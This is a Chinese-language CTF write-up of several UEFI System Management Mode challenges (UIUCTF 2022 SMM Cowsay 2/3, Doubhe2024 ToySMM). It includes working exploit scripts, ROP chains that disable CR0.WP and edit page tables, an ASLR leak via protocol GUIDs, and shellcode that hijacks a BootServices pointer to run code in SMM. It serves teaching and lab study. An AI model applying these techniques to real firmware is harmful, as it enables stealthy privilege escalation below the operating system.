SMM处理程序代码在接收到消息时使用 `mDebugData` 结构，如下所示：

```c
EFI_STATUS
EFIAPI
SmmCowsayHandler (
  IN EFI_HANDLE  DispatchHandle,
  IN CONST VOID  *Context         OPTIONAL,
  IN OUT VOID    *CommBuffer      OPTIONAL,
  IN OUT UINTN   *CommBufferSize  OPTIONAL
  )
{
  EFI_STATUS Status;
  UINTN TempCommBufferSize;
  UINT64 Canary;

  DEBUG ((DEBUG_INFO, "SmmCowsay SmmCowsayHandler Enter\n"));

  if (!CommBuffer || !CommBufferSize)
    return EFI_SUCCESS;

  TempCommBufferSize = *CommBufferSize;

  // ... irrelevant code ...

  Status = SmmCopyMemToSmram(mDebugData.Message, CommBuffer, TempCommBufferSize);
  if (EFI_ERROR(Status))
    goto out;

  // ... irrelevant code ...

  SetMem(mDebugData.Message, sizeof(mDebugData.Message), 0);

  mDebugData.CowsayFunc(CommBuffer, TempCommBufferSize);

out:
  DEBUG ((DEBUG_INFO, "SmmCowsay SmmCowsayHandler Exit\n"));

  return EFI_SUCCESS;
}
```

问题就出在：

```c
Status = SmmCopyMemToSmram(mDebugData.Message, CommBuffer, TempCommBufferSize);
...
...
mDebugData.CowsayFunc(CommBuffer, TempCommBufferSize);
```

这里我们有一个类似 memcpy 的函数，使用 `->MessageLength` 从 `EFI_SMM_COMMUNICATE_HEADER` 的 `->Data` 字段（作为 `CommBuffer` 传递）执行复制字段作为大小（作为 `CommBufferSize` 传递）

那么这里是存在一个溢出的,如果数据大小超过`400`,那么就会覆盖到`CowsayFunc`字段

### 利用

情况看起来很简单：发送 400 字节的垃圾，后跟一个地址，并在系统管理模式内获得 RIP 控制。一旦我们有了 RIP 控制，我们就可以构建一个 ROP 链来完成以下二者中的一个操作

- (A)完全禁用分页并读取标志
- (B)关闭 `CR0.WP` （因为页表是只读的）并修补页面标志的表条目以使其可读。[关于cr0寄存器](https://www.cnblogs.com/chingliu/archive/2011/08/28/2223804.html)

方法A是作者的解决方案。事实上，SMM GDT 中已经有一个很好的 32 位保护模式段描述符，我们可以将其用于代码段

但这里选择使用B方法

不过，构建 ROP 链存在一些问题：在 `call` 到我们的地址之后，我们失去了对执行的控制，因为我们无法控制 SMM 堆栈。简单地用我们的 shellcode 缓冲区的地址覆盖函数指针并在 SMM 中执行任意代码会很好，但正如我们之前所看到的，SMM 无法访问该内存区域，这只会导致崩溃。

qemu启动脚本增加

`-global isa-debugcon.iobase=0x402 -debugcon file:../../debug.log`

现在可以运行挑战并查看 `debug.log` 。在各种调试消息中，EDK2 打印它加载的每个驱动程序的基地址和入口点：

```sh
$ cd handout/run; ./run.sh; cd -
$ cat debug.log | grep 'SMM driver'
Loading SMM driver at 0x00007FE3000 EntryPoint=0x00007FE526B CpuIo2Smm.efi
Loading SMM driver at 0x00007FD9000 EntryPoint=0x00007FDC6E4 SmmLockBox.efi
Loading SMM driver at 0x00007FBF000 EntryPoint=0x00007FCC159 PiSmmCpuDxeSmm.efi
Loading SMM driver at 0x00007F99000 EntryPoint=0x00007F9C851 FvbServicesSmm.efi
Loading SMM driver at 0x00007F83000 EntryPoint=0x00007F8BAD0 VariableSmm.efi
Loading SMM driver at 0x00007EE7000 EntryPoint=0x00007EE99E7 SmmCowsay.efi
Loading SMM driver at 0x00007EDF000 EntryPoint=0x00007EE2684 CpuHotplugSmm.efi
Loading SMM driver at 0x00007EDD000 EntryPoint=0x00007EE2A1E SmmFaultTolerantWriteDxe.efi
```

毫无疑问，所有这些驱动程序的 `.text` 部分都将包含我们可以在 SMM 中执行的代码。让我们使用 EDK2 调试日志提供的基地址来使用 `ROPGadget` 来查找它们：

```bash
cd handout/edk2_artifacts
ROPgadget --binary CpuIo2Smm.efi  --offset 0x00007FE3000 >> ../../gadgets.txt
ROPgadget --binary SmmLockBox.efi --offset 0x00007FD9000 >> ../../gadgets.txt
# ... and so on ...
```

尽管我们有gadget，但我们需要多个gadget来构建有用的 ROP 链。在第一个 `ret` 之后，如果我们不以某种方式将堆栈（RSP）移动到受控内存区域，控制权将返回到 `SmmCowsayHandler` ，因此我们需要的第一个gadget是能够将堆栈迁移到我们想要的位置的一个。

有这么一个非常好的gadget

```c
// MdePkg/Library/BaseLib/X64/LongJump.nasm
CetDone:

    mov     rbx, [rcx]
    mov     rsp, [rcx + 8]
    mov     rbp, [rcx + 0x10]
    mov     rdi, [rcx + 0x18]
    mov     rsi, [rcx + 0x20]
    mov     r12, [rcx + 0x28]
    mov     r13, [rcx + 0x30]
    mov     r14, [rcx + 0x38]
    mov     r15, [rcx + 0x40]
// ...
    jmp     qword [rcx + 0x48]
```

我们的函数指针将使用 `CommBuffer` 作为第一个参数 (RCX) 进行调用，因此跳转到此处将直接从我们提供的数据加载一堆寄存器，包括 RSP。

这非常好，确实作者的解决方案使用它可以轻松迁移堆栈并继续 ROP 链，但是 `ROPgadget` 不够聪明，无法为我们找到这个gadget

所以原作者选用了一种更为复杂的方法

#### step1

无论如何，我们仍然有一个不错的技巧。我们确实无法控制 SMM 堆栈，但是如果我们的某些寄存器溢出到堆栈上怎么办？使用 `ret 0x123` 或 `add rsp, 0x123; ret` 形式的gadget，我们将能够向前移动堆栈指针并使用我们在 SMM 堆栈上控制的任何内容作为另一个gadget。为了检查这一点，我们可以将调试器附加到 QEMU 并在 `SmmCowsayHandler()` 中调用 `mDebugData.CowsayFunc()` 时中断。

我们只需在命令行中添加 `-s` 即可在 QEMU 中启用调试，然后从 GDB 附加到它。

大佬编写了一个简单的 Python GDB 插件来从 `.debug` 文件加载调试符号

```py
import gdb
import os

class AddAllSymbols(gdb.Command):
    def __init__ (self):
        super (AddAllSymbols, self).__init__ ('add-all-symbols',
            gdb.COMMAND_OBSCURE, gdb.COMPLETE_NONE, True)

    def invoke(self, args, from_tty):
        print('Adding symbols for all EFI drivers...')

        with open('debug.log', 'r') as f:
            for line in f:
                if line.startswith('Loading SMM driver at'):
                    line = line.split()
                    base = line[4]
                elif line.startswith('Loading driver at') or line.startswith('Loading PEIM at'):
                    line = line.split()
                    base = line[3]
                else:
                    continue

                path = 'handout/edk2_artifacts/' + line[-1].replace('.efi', '.debug')
                if os.path.isfile(path):
                    gdb.execute('add-symbol-file ' + path + ' -readnow -o ' + base)

AddAllSymbols()
```

漏洞利用的第一部分与 SMM Cowsay 1 相同：获取 `BootServices->AllocatePool` 和 `->LocateProtocol` ，找到 `SmmCommunication` 协议，分配一些内存进行写入我们的消息，并通过其 SMI 处理程序将其发送到 `SmmCowsay` 。唯一改变的是我们发送的内容：这次 `EFI_SMM_COMMUNICATE_HEADER` 的 `->Data` 字段将填充 400 字节的垃圾字符串，再加上 8 个字节以覆盖函数指针。

我们将使用易于识别的值填充所有未使用的通用寄存器，以便我们可以看到堆栈上溢出的内容：

```py
input('Attach GDB now and press [ENTER] to continue...')

payload = 'A'.encode('utf-16-le') * 200 + p64(0x4141414141414141)

code = asm(f'''
    /* Copy data into allocated buffer */
    lea rsi, qword ptr [rip + data]
    mov rdi, {buffer}
    mov rcx, {0x18 + len(payload)}
    cld
    rep movsb

    /* Communicate(mSmmCommunication, buffer, NULL) */
    mov rcx, {mSmmCommunication}
    mov rdx, {buffer}
    xor r8, r8
    mov rax, {Communicate}

    mov ebx, 0x0b0b0b0b
    mov esi, 0x01010101
    mov edi, 0x02020202
    mov ebp, 0x03030303
    mov r9 , 0x09090909
    mov r10, 0x10101010
    mov r11, 0x11111111
    mov r12, 0x12121212
    mov r13, 0x13131313
    mov r14, 0x14141414
    mov r15, 0x15151515
    call rax

    test rax, rax
    jnz fail
    ret

fail:
    ud2

data:
    .octa {gEfiSmmCowsayCommunicationGuid} /* Buffer->HeaderGuid */
    .quad {len(payload)}                   /* Buffer->MessageLength */
    /* payload will be appended here to serve as Buffer->Data */
''')

conn.sendline(code.hex().encode() + payload.hex().encode() + b'\ndone')
conn.interactive() # Let's see what happens
```

现在我们可以使用以下脚本启动漏洞利用并附加 GDB：

```sh
$ cat script.gdb
target remote :1234

source gdb_plugin.py
add-all-symbols

break *(SmmCowsayHandler + 0x302)
continue
```

```sh
gdb -x script.gdb
...
Breakpoint 1, 0x0000000007ee92c5 in SmmCowsayHandler (CommBufferSize=<optimized out>, CommBuffer=0x69bb030, ...
(gdb) i r rax
rax            0x4141414141414141  4702111234474983745

(gdb) si
0x4141414141414141 in ?? ()

(gdb) x/100gx $rsp
0x7fb6a78:  0x0000000007ee92c7  0x0000000007ffa8d8
0x7fb6a88:  0x0000000007ff0bc5  0x00000000069bb030
0x7fb6a98:  0x0000000007fb6c38  0x0000000007fb6b80
...
...
...
0x7fb6b48:  0x00000000069bb018  0x0000000013131300
0x7fb6b58:  0x0000000014141414  0x0000000015151515
```

看起来 R13（除了 LSB）、R14 和 R15 不知何故在 `rsp + 0xe0` 处溢出到堆栈上。从 `call rax` 返回后， `SmmCowsayHandler` 中的代码执行以下操作

```sh
(gdb) x/30i SmmCowsayHandler + 0x302
   0x7ee92c5 <SmmCowsayHandler+770>:    call   rax
   0x7ee92c7 <SmmCowsayHandler+772>:    test   bl,bl
   ... a bunch of useless stuff ...
   0x7ee92f7 <SmmCowsayHandler+820>:    add    rsp,0x40
   0x7ee92fb <SmmCowsayHandler+824>:    xor    eax,eax
   0x7ee92fd <SmmCowsayHandler+826>:    pop    rbx
   0x7ee92fe <SmmCowsayHandler+827>:    pop    rsi
   0x7ee92ff <SmmCowsayHandler+828>:    pop    rdi
   0x7ee9300 <SmmCowsayHandler+829>:    pop    r12
   0x7ee9302 <SmmCowsayHandler+831>:    pop    r13
   0x7ee9304 <SmmCowsayHandler+833>:    ret
```

因此，在最后一个 `ret` 时，我们将使寄存器溢出到堆栈上的距离更近。非常方便的是，在我们转储的小工具中，在 `VariableSmm.efi + 0x8a49` 处有一个 `ret 0x70` 。我们可以使用这个小工具将 RSP 精确地**移动到溢出的 R14 之上**，从而使我们能够执行另一个 `pop rsp; ret` 形式的gadget，这将从 R15 的值中获取 RSP 的新值堆栈！在此之后，我们完全控制了堆栈，我们可以编写更长的ROP链。

#### step 2

迁移堆栈并启动真正的 ROP 链后，我们需要以下gadget

- 设置 CR0 以便能够禁用 `CR0.WP` 编辑页表。
- 写入任意地址的内存以覆盖标志地址的页表条目。
- 从内存读入寄存器以获得标志。

只要有一点耐心，所有这些都可以轻松找到，因为我们手上有很多gadget

由于地址不会改变，所以我们实际上不需要担心遍历页表：我们只需使用 GDB 找到 `0x44440000` 的页表条目的地址，然后将其硬编码到漏洞利用中:

```sh
(gdb) set $lvl4_idx = (0x44440000 >> 12 + 9 + 9 + 9) & 0x1ff
(gdb) set $lvl3_idx = (0x44440000 >> 12 + 9 + 9) & 0x1ff
(gdb) set $lvl2_idx = (0x44440000 >> 12 + 9) & 0x1ff
(gdb) set $lvl1_idx = (0x44440000 >> 12) & 0x1ff
(gdb) set $lvl4_entry = *(unsigned long *)($cr3 + 8 * $lvl4_idx)
(gdb) set $lvl3_entry = *(unsigned long *)(($lvl4_entry & 0xffffffff000) + 8 * $lvl3_idx)
(gdb) set $lvl2_entry = *(unsigned long *)(($lvl3_entry & 0xffffffff000) + 8 * $lvl2_idx)

(gdb) set $lvl1_entry_addr = ($lvl2_entry & 0xffffffff000) + 8 * $lvl1_idx
(gdb) set $lvl1_entry      = *(unsigned long *)$lvl1_entry_addr

(gdb) printf "PTE at 0x%lx, value = 0x%016lx\n", $lvl1_entry_addr, $lvl1_entry

PTE at 0x7ed0200, value = 0x8000000044440066
```

请注意 `0x8000000044440066` 设置位 63 (NX)与位 0 , 1 未设置（不存在，不可读写）。我们需要设置位 0 以便将页面标记为存在，因此我们想要的值为 `0x8000000044440067` 。

从 GDB 检查 CR0 的值，我们得到 `0x80010033` ：关闭 WP 位会得到 `0x80000033` ，所以这就是我们在尝试编辑页表条目之前要写入 CR0 的内容在 `0x7ed0200` 。

找到我们需要的gadegt后，真正的 ROP 链是这样的：

```py
ret_0x70 = 0x7F83000 + 0x8a49 # VariableSmm.efi + 0x8a49: ret 0x70
payload  = 'A'.encode('utf-16-le') * 200 + p64(ret_0x70)

real_chain = [
    # Unset CR0.WP
    0x7f8a184 , # pop rax ; ret
    0x80000033, # -> RAX
    0x7fcf70d , # mov cr0, rax ; wbinvd ; ret

    # Set PTE of flag page as present
    # PTE at 0x7ed0200, original value = 0x8000000044440066
    0x7f8a184         , # pop rax ; ret
    0x7ed0200         , # -> RAX
    0x7fc123d         , # pop rdx ; ret
    0x8000000044440067, # -> RDX
    0x7fc9385         , # mov dword ptr [rax], edx ; xor eax, eax ;
                        # pop rbx ; pop rbp ; pop r12 ; ret
    0x1337, # filler
    0x1337, # filler
    0x1337, # filler

    # Read flag into RAX and then let everything chain
    # crash to simply leak it from the register dump
    0x7ee8222 , # pop rsi ; ret (do not mess up RAX with sub/add)
    0x0       , # -> RSI
    0x7fc123d , # pop rdx ; ret (do not mess up RAX with sub/add)
    0x0       , # -> RDX
    0x7ee82fe , # pop rdi ; ret
    0x44440000, # -> RDI (flag address)
    0x7ff7b2c , # mov rax, qword ptr [rdi] ; sub rsi, rdx ; add rax, rsi ; ret
]
```

将flag读到rax寄存器中

然后执行几次即可获得完整的flag

## uictf2022-cowsay3

题目描述

```
We fired that engineer. Unfortunately, other engineers refused to touch this code, but instead suggested to integrate some ASLR code found online. Additionally, we hardened the system with SMM_CODE_CHK_EN and kept DEP on. Now that we have the monster combination of ASLR+DEP, we should surely be secure, right?
```

在之前的基础上又添加了ASLR以及DEP,但好在smmcowsay.efi的代码并没有改变

1. `SMM_CODE_CHK_EN` 已启用：这是 `MSR_SMM_FEATURE_CONTROL` MSR中的一个位，它控制SMM是否可以执行其他两个MSR定义的范围之外的代码： `IA32_SMRR_PHYSBASE` 和 `IA32_SMRR_PHYSMASK` （基本上在SMRAM之外）。当设置 `SMM_CODE_CHK_EN` 时， `MSR_SMM_FEATURE_CONTROL` 的“Lock”位也在 QEMU 中设置，因此无法禁用此检查。

   这并不是真正的问题，因为我们并没有真正在 SMRAM 之外执行任何代码。假设我们找到了正确的小工具，我们已经可以通过一个简单的 ROP 链（利用 SMRAM 中已有的代码）获得我们想要的东西。
2. ASLR 已添加到 EDK2（<https://github.com/jyao1/SecurityEx来自> jyao1/SecurityEx 的原始补丁，有一些细微的更改）：现在每个驱动程序都加载到不同的地址，该地址会更改每次启动，并使用 `rdrand` 指令获取 10 位熵。不用说，这使得像我们之前的漏洞利用那样使用硬编码地址变得不可能。

### 利用

解决ASLR最常见的办法就是泄露一个基址

我们如何泄露一些SMM地址以击败ASLR？ EDK2 驱动程序注册了一堆协议。每个协议都有自己的 GUID，使用有效的 GUID 调用 `BootServices->LocateProtocol` 将返回指向协议结构的指针（如果存在），该结构驻留在实现协议的驱动程序中！这允许我们泄漏实现在执行代码时注册的协议的任何驱动程序的基地址（在简单的减法之后）

如果我们查看 EDK2 源代码中的文件[MdePkg/MdePkg.dec](https://github.com/tianocore/edk2/blob/1774a44ad91d01294bace32b0060ce26da2f0140/MdePkg/MdePkg.dec)，我们会看到一堆针对不同协议的 GUID。甚至无需浪费时间检查源代码的其他部分，我们就可以将它们全部转储并尝试请求其中的每一个，直到找到一个看起来有趣的地址。

再次，修补 `run.sh` 脚本，让 QEMU 将 EDK2 调试输出转储到文件中，就像我们对 SMM Cowsay 2 所做的那样，我们可以找到 SMBASE，在编写漏洞利用程序时假设它是 SMRAM 的起始地址。理论上，SMRAM可以在SMBASE之前和之后扩展，根据Intel Doc，SMBASE只是标记用于查找SMI处理程序和保存状态区域的入口点的基地址。

`CPU[000] APIC ID=0000 SMBASE=07FAF000 SaveState=07FBEC00 Size=00000400`

现在，使用我们在之前的两个挑战中使用的相同代码，我们可以检查 `MdePkg/MdePkg.dec` 中列出的每个协议 GUID，并查看返回的地址是否在 SMBASE 之后:

```py
with open('debug.log') as f:
    for line in f:
        if line.startswith('CPU[000]  APIC ID=0000  SMBASE='):
            smbase = int(line[31:31 + 8], 16)

# Manually or programmatically extract GUIDs from MdePkg/MdePkg.dec

for guid in guids:
    code = asm(f'''
        /* LocateProtocol(&guid, NULL, &protocol) */
        lea rcx, qword ptr [rip + guid]
        xor rdx, rdx
        lea r8, qword ptr [rip + protocol]
        mov rax, {LocateProtocol}
        call rax

        test rax, rax
        jnz fail

        mov rax, qword ptr [rip + protocol]
        ret

    fail:
        ud2

    guid:
        .octa {guid}
    protocol:
    ''')
    conn.sendline(code.hex().encode() + b'\ndone')

    conn.recvuntil(b'RAX: 0x')
    proto = int(conn.recvn(16), 16)

    if proto > smbase:
        log.info('Interesting protocol: GUID = 0x%x, ADDR = 0x%x', guid, proto)
```

果然，通过让脚本运行足够的时间，我们发现 `gEfiSmmConfigurationProtocolGuid` 返回一个指向协议地址的指针。查看已加载驱动程序的 `debug.log` ，我们可以看到该地址位于 `PiSmmCpuDxeSmm.efi` SMM 驱动程序内部，简单的减法即可得出其基地址。

### gadget

现在我们可以看一下 `PiSmmCpuDxeSmm.efi` 中的gadgets。事实证明，我们很幸运：

- 从 GDB 来看，我们仍然有 R13、R14 和 R15 以完全相同的偏移量溢出到 SMI 堆栈上。
- 我们可以向前移动堆栈指针： `ret 0x6d`
- 我们可以翻转堆栈： `pop rsp; ret`
- 我们可以弹出 RAX 和其他寄存器： `pop rax ; pop rbx ; pop r12 ; ret`
- 我们可以设置CR0： `mov cr0, rax ; wbinvd ; ret`
- 我们有一个 write-what-where 原语： `mov qword ptr [rbx], rax ; pop rbx ; ret`

我们没有更多好的gadgets可以使用，所以这次在禁用 CR0.WP 后，我们不再使用 ROP 编写整个漏洞利用程序，而是使用 write-what-where gadget 来覆盖 `PiSmmCpuDxeSmm.efi` 的一段 `.text` 带有第 2 阶段 shellcode，然后简单地跳转到它。
唯一有点烦人的部分是 `ret 0x6d` gadget 将堆栈向前移动：这将导致堆栈未对齐，落在堆栈上溢出的 R13 值的 2 个最高有效字节中。**这不是一个真正的问题，幸运的是 CPU（或者更好的是 QEMU）似乎并不关心未对齐的堆栈指针。**我们只需使用 R{13,14,15} 进行一些位移即可将值很好地放入堆栈中。

```c
# SmmConfigurationProtocol leaked using LocateProtocol(gEfiSmmConfigurationProtocolGuid)
PiSmmCpuDxeSmm_base = SmmConfigurationProtocol - 0x16210
PiSmmCpuDxeSmm_text = PiSmmCpuDxeSmm_base + 0x1000

log.success('SmmConfigurationProtocol    @ 0x%x', SmmConfigurationProtocol)
log.success('=> PiSmmCpuDxeSmm.efi       @ 0x%x', PiSmmCpuDxeSmm_base)
log.success('=> PiSmmCpuDxeSmm.efi .text @ 0x%x', PiSmmCpuDxeSmm_text)

new_smm_stack   = buffer + 0x800
ret_0x6d        = PiSmmCpuDxeSmm_base + 0xfc8a  # ret 0x6d
flip_stack      = PiSmmCpuDxeSmm_base + 0x3c1c  # pop rsp ; ret
pop_rax_rbx_r12 = PiSmmCpuDxeSmm_base + 0xd228  # pop rax ; pop rbx ; pop r12 ; ret
mov_cr0_rax     = PiSmmCpuDxeSmm_base + 0x10a7d # mov cr0, rax ; wbinvd ; ret
write_primitive = PiSmmCpuDxeSmm_base + 0x3b8f  # mov qword ptr [rbx], rax ; pop rbx ; ret

payload  = 'A'.encode('utf-16-le') * 200 + p64(ret_0x6d)
```

正如我们刚才所说，我们将使用一些gadgets来创建 ROP 链，这些gadgets会将第二阶段 shellcode 写入 `PiSmmCpuDxeSmm.efi` 的 `.text` 中，然后跳转到它。该 shellcode 必须遍历页表（这次由于 ASLR，我们无法预先计算 PTE 的地址），设置 PTE 上的当前位，然后将标志读入（一个或多个）寄存器。

```py
stage2_shellcode = asm(f'''
    movabs rbx, 0xffffffff000

    /* Walk page table */
    mov rax, cr3
    mov rax, qword ptr [rax]
    and rax, rbx
    mov rax, qword ptr [rax + 8 * 0x1]
    and rax, rbx
    mov rax, qword ptr [rax + 8 * 0x22]
    and rax, rbx
    mov rbx, rax
    mov rax, qword ptr [rax + 8 * 0x40]

    /* Set present bit */
    or al, 1
    mov qword ptr [rbx + 8 * 0x40], rax

    /* Read flag and die so regs get dumped, GG! */
    movabs rax, 0x44440000
    mov rax, qword ptr [rax]
    ud2
''')
```

### Putting it all together

```py
real_chain = [
    # Unset CR0.WP
    pop_rax_rbx_r12, # pop rax ; pop rbx ; pop r12 ; ret
    0x80000033     , # -> RAX
    0xdeadbeef     , # filler
    0xdeadbeef     , # filler
    mov_cr0_rax    , # mov cr0, rax ; wbinvd ; ret
]

# Now that CR0.WP is unset, we can just patch SMM code and jump to it!
# Make the ROP chain write the stage 2 shellcode at PiSmmCpuDxeSmm_text
# 8 bytes at a time, then jump into it
for i in range(0, len(stage2_shellcode), 8):
    chunk = stage2_shellcode[i:i + 8].ljust(8, b'\x90')
    chunk = u64(chunk)

    real_chain += [
        pop_rax_rbx_r12        , # pop rax ; pop rbx ; pop r12 ; ret
        chunk                  , # -> RAX
        PiSmmCpuDxeSmm_text + i, # -> RBX
        0xdeadbeef             ,
        write_primitive        , # mov qword ptr [rbx], rax ; pop rbx ; ret
        0xdeadbeef
    ]

real_chain += [PiSmmCpuDxeSmm_text]

# Transform real ROP chain into .quad directives to embed in the shellcode:
#   .quad 0x7f8a184
#   .quad 0x80000033
#    ...
real_chain_size = len(real_chain) * 8
real_chain      = '.quad ' + '\n.quad '.join(map(str, real_chain))
```

**SMM的代码段是可写的,应该不是本题专属**

## Doubhe2024-ToySMM

*有了前面三题的基础,这不是乱杀*

先跑一下`run.sh`,看看程序是怎样运行的

启动后弹出了这么一个窗口

```sh
UEFI Interactive Shell v2.2
EDK II
UEFI v2.70 (EDK II, 0x00010000)
Mapping table
      FS0: Alias(s):HD0a65535a1:;BLK1:
          PciRoot(0x0)/Pci(0x1F,0x2)/Sata(0x0,0xFFFF,0x0)/HD(1,MBR,0xBE1AFDFA,0x3F,0xFBFC1)
     BLK0: Alias(s):
          PciRoot(0x0)/Pci(0x1F,0x2)/Sata(0x0,0xFFFF,0x0)
     BLK2: Alias(s):
          PciRoot(0x0)/Pci(0x1F,0x2)/Sata(0x2,0xFFFF,0x0)
Shell> fs0:
FS0:\> mem
Memory Address 00000000069EE018 78 Bytes
  069EE018: 49 42 49 20 53 59 53 54-46 00 02 00 78 00 00 00  *IBI SYSTF...x...*
  069EE028: F8 83 E2 1D 00 00 00 00-18 D1 9B 06 00 00 00 00  *................*
  069EE038: 00 00 01 00 00 00 00 00-98 DF F6 05 00 00 00 00  *................*
  069EE048: F0 22 F6 05 00 00 00 00-18 68 20 06 00 00 00 00  *.".......h .....*
  069EE058: 20 D1 79 05 00 00 00 00-18 C9 F6 05 00 00 00 00  * .y.............*
  069EE068: 90 21 F6 05 00 00 00 00-98 EB 9E 06 00 00 00 00  *.!..............*
  069EE078: 80 6B FD 06 00 00 00 00-0A 00 00 00 00 00 00 00  *.k..............*
  069EE088: 98 EC 9E 06 00 00 00 00-                         *........*

Valid EFI Header at Address 00000000069EE018
---------------------------------------------
System: Table Structure size 00000078 revision 00020046
ConIn (0000000005F622F0) ConOut (000000000579D120) StdErr (0000000005F62190)
Runtime Services 00000000069EEB98
Boot Services    0000000006FD6B80
SAL System Table 0000000000000000
ACPI Table       0000000006B7E000
ACPI 2.0 Table   0000000006B7E014
MPS Table        0000000000000000
SMBIOS Table     00000000069D7000
FS0:\> ToyApp
$$$$$$$$$$$$$$$$$$$$$$$$$
$$                     $$
$$  UEFI BackDoor :)   $$
$$  Ring 0 priviledge  $$
$$                     $$
$$$$$$$$$$$$$$$$$$$$$$$$$

Type some shellcode with 'DONE' on a seperate line and press enter to execute.
Type 'QUIT' to quit the program.
Your shellcode:
```

熟悉的uefishell任意执行shellcode

### TOYSMM

使用uefitools处理OVMF_CODE.fd

工具打开固件包后,搜索题目的名字关键字`Toy`

将找到的SMM驱动模块dump下来并ida打开

直奔`ChildSwSmiHandler`函数

```c
EFI_STATUS __fastcall ChildSwSmiHandler(
        EFI_HANDLE DispatchHandle,
        const void *Context,
        _BYTE *CommBuffer,
        UINTN *CommBufferSize)
{
  int v5; // [rsp+0h] [rbp-24h] BYREF
  char v6[32]; // [rsp+4h] [rbp-20h] BYREF

  if ( !CommBuffer || !CommBufferSize )
    return 0x8000000000000002ui64;
  v5 = 0x41414141;
  if ( !sub_2340(CommBuffer + 16, &v5, 3i64) )
    gBS->LocateProtocol(&EFI_ACPI_TABLE_PROTOCOL_GUID, 0i64, (void **)v6);
  if ( &v5 != (int *)0x23330000 )
  {
    if ( !sub_2340((_BYTE *)0x23330000, &v5, 3i64) )
      sub_1000();
  }
  return 0i64;
}
```

`sub_2340`函数用于匹配内存是否相等

```c
unsigned __int64 __fastcall sub_2340(_BYTE *a1, _BYTE *a2, __int64 a3)
{
  bool v6; // zf

  do
  {
    if ( !a3 )
      break;
    v6 = *a1++ == *a2++;
    --a3;
  }
  while ( v6 );
  return (unsigned __int8)*(a1 - 1) - (unsigned __int64)(unsigned __int8)*(a2 - 1);
}
```

`sub_1000()`就直接getflag了

但是无论如何第二个条件是一定不会满足的

即

```py
if ( !sub_2340((_BYTE *)0x23330000, &v5, 3i64) )
      sub_1000();
```

是永远不可能满足的

不过我们可以看到无论如何都是会执行

`gBS->LocateProtocol(&EFI_ACPI_TABLE_PROTOCOL_GUID, 0i64, (void **)v6);`的

**而且在DXE态下,我们是具有修改bootservice的权限的**,那岂不是可以直接修改LocateProtocol函数指针为`sub_1000()`,然后发送SMI即可在**SMM状态**下任意地址执行

**exp:**

```py
from pwn import *

context(arch='amd64')
context.log_level='debug'
p = process('./run.sh')

p.recvuntil(b'Boot Services    ')
boot_service = int(p.recvline(), 16)

log.info('BootService @ 0x%x', boot_service)

p.recvline()

AllocatePool = 0x6fd12f1
LocateProtocol = 0x6fcc7b4
mSmmCommunication = 0x6ad9310
Communicate = 0x6ad6abf
Guid = 0x9D76F4B1548E0872EC86B7F3B31CF11E

EfiRuntimeServicesData = 6

code = asm(f'''
    /* AllocatePool(EfiRuntimeServicesData, 0x1000, &buffer) */
    mov rcx, {EfiRuntimeServicesData}
    mov rdx, 0x1000
    lea r8, qword ptr [rip + buffer]
    mov rax, {AllocatePool}
    call rax

    test rax, rax
    jnz fail

    mov rax, qword ptr [rip + buffer]
    ret

fail:
    ud2

buffer:
''')
p.sendline(code.hex().encode() + b'\ndone')

p.recvuntil(b'RAX: 0x')
buffer = int(p.recvn(16), 16)
log.success('Allocated buffer @ 0x%x', buffer)
#//backdoor 0x7F06000
code = asm(f'''
    mov qword ptr [{boot_service + 320}], 0x7F06000
    /* Copy data into allocated buffer */
    lea rsi, qword ptr [rip + data]
    mov rdi, {buffer}
    mov rcx, 0x38
    cld
    rep movsb

    /* Communicate(mSmmCommunication, buffer, NULL) */
    mov rcx, {mSmmCommunication}
    mov rdx, {buffer}
    mov r8, {buffer+0x30}
    mov rax, {Communicate}
    call rax

    test rax, rax
    jnz fail
    mov r12, 0x23330000
    ret

fail:
    ud2

data:
    .octa {Guid}  /* Buffer->HeaderGuid */
    .quad 0x18                              /* Buffer->MessageLength */
    .quad 0                                 /* Buffer->Data */
    .quad 0
    .quad 0x41414141
    .quad 0x30
''')

p.sendline(code.hex().encode())
p.sendline(b'done')

p.interactive()
```

或者直接修改全局变量并使用out触发smi

~~不过还不是很清楚是怎么定位这些全局变量的(**特别是smm_buffer**),反编译去找?,不太懂,所以还是更喜欢第一种方法~~(已解决)

```py
from pwn import *
context.arch = 'amd64'

p = process("./run.sh", shell=True)

ru = lambda x : p.recvuntil(x)
sn = lambda x : p.send(x)
rl = lambda : p.recvline()
sl = lambda x : p.sendline(x)
rv = lambda x : p.recv(x)
sa = lambda a,b : p.sendafter(a,b)
sla = lambda a,b : p.sendlineafter(a, b)

context.log_level = "debug"
smm_buffer = 0x6ad9380
guid = bytes.fromhex('1EF11CB3F3B786EC72088E54B1F4769D')
CommBuffer_offset = 56
BufferSize_offset = CommBuffer_offset + 8
ReturnStatus_offset = BufferSize_offset + 8
bootservice = 0x6FD6B80
backdoor = 0x7F06000
payload = asm('''

mov rcx, 0x6FD6B80				/* gBS->LocateProtocol = PrintFlag */
add rcx, 0x140
mov rdx, 0x7F06000
mov [rcx], rdx

mov rcx, 0x6ad9400				/* CommBuffer->HeaderGuid = ToySmmGuid */
mov rdx, 0xEC86B7F3B31CF11E
mov [rcx], rdx
add rcx, 8
mov rdx, 0x9D76F4B1548E0872
mov [rcx], rdx
add rcx, 8						/* CommBuffer->MessageLength = 4 */
mov rdx, 0x4
mov [rcx], rdx
add rcx, 24						/* CommBuffer->Data[24] = 'AAAA' */
mov rdx, 0x41414141
mov [rcx], rdx
add rcx, 8

mov rcx, 0x6ad93b8				/* mSmmCorePrivateData->CommunicationBuffer = CommBuffer */
mov rdx, 0x6ad9400
mov [rcx], rdx
add rcx, 8						/* mSmmCorePrivateData->BufferSize = 0x1c */
mov rdx, 0x1c
mov [rcx], rdx

xor eax, eax					/* SMI */
mov dx, 0xb2
mov al, 0x00
outb dx, al
''')

ru('Your shellcode:')
raw_input(">")
sl(payload.hex())
sl("DONE")
p.interactive()
```

# 拾遗

## 函数调用栈

我们任意反汇编一个UEFI程序都可以看到其调用约定是[Microsoft x64](https://learn.microsoft.com/en-us/cpp/build/x64-calling-convention?view=msvc-170)，因此参数在RCX、RDX、R8、R9中，然后堆栈。

## uefishell

大多数的uefi类题目,最终提供给我们的交互接口都是一个[uefishell](https://github.com/pbatard/UEFI-Shell),其允许我们直接输入机器码的十六进制表示,然后去以`ring 0`的身份去执行

然后出题人自己打上一些patch

最后我们能够直接看到的efi程序,一般就是这个

然后其一般还会能够与一个SMM驱动程序交互

当然其实也不一定,也有菜单类的uefi题目

## GUID

UEFI中每一个protocol与服务都会有一个GUID(全局唯一标识符Globally Unique Identifier)

很多交互接口都需要用到guid去寻找对应的protocol

在ida中很容易找到对应的guid

